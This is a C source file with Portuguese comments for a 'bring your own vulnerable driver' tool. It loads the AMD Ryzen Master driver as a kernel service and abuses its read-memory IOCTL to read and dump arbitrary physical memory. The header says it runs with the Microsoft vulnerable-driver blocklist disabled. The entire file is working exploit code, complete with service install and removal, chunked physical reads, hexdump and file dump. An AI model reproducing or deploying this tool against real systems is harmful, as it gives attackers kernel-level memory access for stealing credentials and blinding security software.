// byovd-phys.c — primitiva de memoria fisica via AMDRyzenMasterDriver (BYOVD).
// Bancada Hv-1, Win10 19045, SB ON (blocklist MS desabilitada — verificado
// 10/23 via banner do kdu). Interface extraida de kdu idrv/amd.h:
//   device \\.\AMDRyzenMasterDriverV* (V20 no pack do kdu; variar por versao)
//   IOCTL_AMDRM_READ_MEMORY  = 0x81112F08  {PHYSICAL_ADDRESS pa; ULONG size}
//   IOCTL_AMDRM_WRITE_MEMORY = 0x81112F0C  (request + dados apos o header)
// Uso:
//   byovd-phys load <sys-path>      cria/inicia o servico (idempotente)
//   byovd-phys unload               para/remove o servico
//   byovd-phys read <pa> <size>     hexdump stdout (size <= 1MB)
//   byovd-phys dump <pa> <size> <f> grava binario em arquivo
//   byovd-phys selftest             le 4K em PA 0x1000 e imprime
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

#define IOCTL_RM_READ   0x81112F08u
#define IOCTL_RM_WRITE  0x81112F0Cu
#define SVC_NAME        L"ByovdRM"
#define CHUNK           0x1000u

#pragma pack(push, 1)
typedef struct _RM_REQ {
    UINT64 PhysicalAddress;
    ULONG  Size;
} RM_REQ;
#pragma pack(pop)

static HANDLE OpenRm(VOID)
{
    static const WCHAR* names[] = {
        L"\\\\.\\AMDRyzenMasterDriverV20", L"\\\\.\\AMDRyzenMasterDriverV19",
        L"\\\\.\\AMDRyzenMasterDriverV18", L"\\\\.\\AMDRyzenMasterDriverV17",
        L"\\\\.\\AMDRyzenMasterDriverV16", L"\\\\.\\AMDRyzenMasterDriverV15",
        L"\\\\.\\AMDRyzenMasterDriverV14", L"\\\\.\\AMDRyzenMasterDriverV13",
        L"\\\\.\\AMDRyzenMasterDriver",
    };
    for (int i = 0; i < (int)(sizeof(names)/sizeof(names[0])); i++) {
        HANDLE h = CreateFileW(names[i], GENERIC_READ|GENERIC_WRITE,
                               FILE_SHARE_READ|FILE_SHARE_WRITE, NULL,
                               OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            wprintf(L"[+] device aberto: %s\n", names[i]);
            return h;
        }
    }
    return INVALID_HANDLE_VALUE;
}

static int LoadDriver(const WCHAR* sysPath)
{
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) { printf("[-] OpenSCManager err=%lu\n", GetLastError()); return 1; }
    SC_HANDLE svc = CreateServiceW(scm, SVC_NAME, SVC_NAME,
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL, sysPath, NULL, NULL, NULL, NULL, NULL);
    if (!svc && GetLastError() == ERROR_SERVICE_EXISTS)
        svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
    if (!svc) { printf("[-] CreateService err=%lu\n", GetLastError()); CloseServiceHandle(scm); return 1; }
    if (!StartServiceW(svc, 0, NULL)) {
        DWORD e = GetLastError();
        if (e != ERROR_SERVICE_ALREADY_RUNNING) {
            printf("[-] StartService err=%lu (0x%lx)\n", e, e);
            CloseServiceHandle(svc); CloseServiceHandle(scm); return 1;
        }
    }
    printf("[+] servico ativo\n");
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    return 0;
}

static int UnloadDriver(VOID)
{
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return 1;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
    if (!svc) { CloseServiceHandle(scm); return 1; }
    SERVICE_STATUS ss;
    ControlService(svc, SERVICE_CONTROL_STOP, &ss);
    DeleteService(svc);
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    printf("[+] servico removido\n");
    return 0;
}

static int RmRead(HANDLE h, UINT64 pa, PUCHAR out, ULONG size)
{
    // request: header in; out = header + data
    ULONG outSize = (ULONG)sizeof(RM_REQ) + size;
    PUCHAR buf = (PUCHAR)VirtualAlloc(NULL, outSize, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return 0;
    if (!VirtualLock(buf, outSize)) { VirtualFree(buf, 0, MEM_RELEASE); return 0; }
    RM_REQ* req = (RM_REQ*)buf;
    req->PhysicalAddress = pa;
    req->Size = size;
    DWORD bytes = 0;
    BOOL ok = DeviceIoControl(h, IOCTL_RM_READ, req, sizeof(RM_REQ),
                              buf, outSize, &bytes, NULL);
    if (ok)
        memcpy(out, buf + sizeof(RM_REQ), size);
    VirtualUnlock(buf, outSize);
    VirtualFree(buf, 0, MEM_RELEASE);
    return ok ? 1 : 0;
}

static UINT64 ParseU64(const char* s) { return _strtoui64(s, NULL, 0); }

int main(int argc, char** argv)
{
    if (argc < 2) {
        printf("byovd-phys load <sys> | unload | read <pa> <size> | dump <pa> <size> <file> | selftest\n");
        return 1;
    }
    if (!_stricmp(argv[1], "load")) {
        if (argc < 3) return 1;
        WCHAR w[MAX_PATH];
        MultiByteToWideChar(CP_UTF8, 0, argv[2], -1, w, MAX_PATH);
        return LoadDriver(w);
    }
    if (!_stricmp(argv[1], "unload"))
        return UnloadDriver();

    HANDLE h = OpenRm();
    if (h == INVALID_HANDLE_VALUE) {
        printf("[-] device AMDRyzenMasterDriver* nao abriu (rode 'load' antes)\n");
        return 2;
    }

    if (!_stricmp(argv[1], "selftest")) {
        UCHAR buf[16];
        if (!RmRead(h, 0x1000, buf, sizeof(buf))) {
            printf("[-] selftest: leitura PA 0x1000 falhou err=%lu\n", GetLastError());
            CloseHandle(h); return 3;
        }
        printf("[+] PA 0x1000:");
        for (int i = 0; i < 16; i++) printf(" %02X", buf[i]);
        printf("\n");
        CloseHandle(h);
        return 0;
    }

    if (!_stricmp(argv[1], "read") || !_stricmp(argv[1], "dump")) {
        if (argc < 4) { CloseHandle(h); return 1; }
        UINT64 pa = ParseU64(argv[2]);
        ULONG size = (ULONG)ParseU64(argv[3]);
        if (size == 0 || size > 0x100000) { printf("[-] size 1..1MB\n"); CloseHandle(h); return 1; }
        PUCHAR data = (PUCHAR)malloc(size);
        if (!data) { CloseHandle(h); return 1; }
        ULONG done = 0;
        while (done < size) {
            ULONG c = (size - done > CHUNK) ? CHUNK : (size - done);
            if (!RmRead(h, pa + done, data + done, c)) {
                printf("[-] leitura falhou em PA 0x%llX err=%lu\n", pa + done, GetLastError());
                free(data); CloseHandle(h); return 3;
            }
            done += c;
        }
        if (argv[1][1] == 'e' || argv[1][1] == 'E') {  // read
            for (ULONG i = 0; i < size; i += 16) {
                printf("%08llX  ", pa + i);
                for (ULONG j = 0; j < 16 && i + j < size; j++) printf("%02X ", data[i + j]);
                printf("\n");
            }
        } else {  // dump
            if (argc < 5) { free(data); CloseHandle(h); return 1; }
            FILE* f = fopen(argv[4], "wb");
            if (!f) { printf("[-] fopen\n"); free(data); CloseHandle(h); return 1; }
            fwrite(data, 1, size, f);
            fclose(f);
            printf("[+] %lu bytes -> %s\n", size, argv[4]);
        }
        free(data);
        CloseHandle(h);
        return 0;
    }

    CloseHandle(h);
    printf("[-] comando desconhecido\n");
    return 1;
}
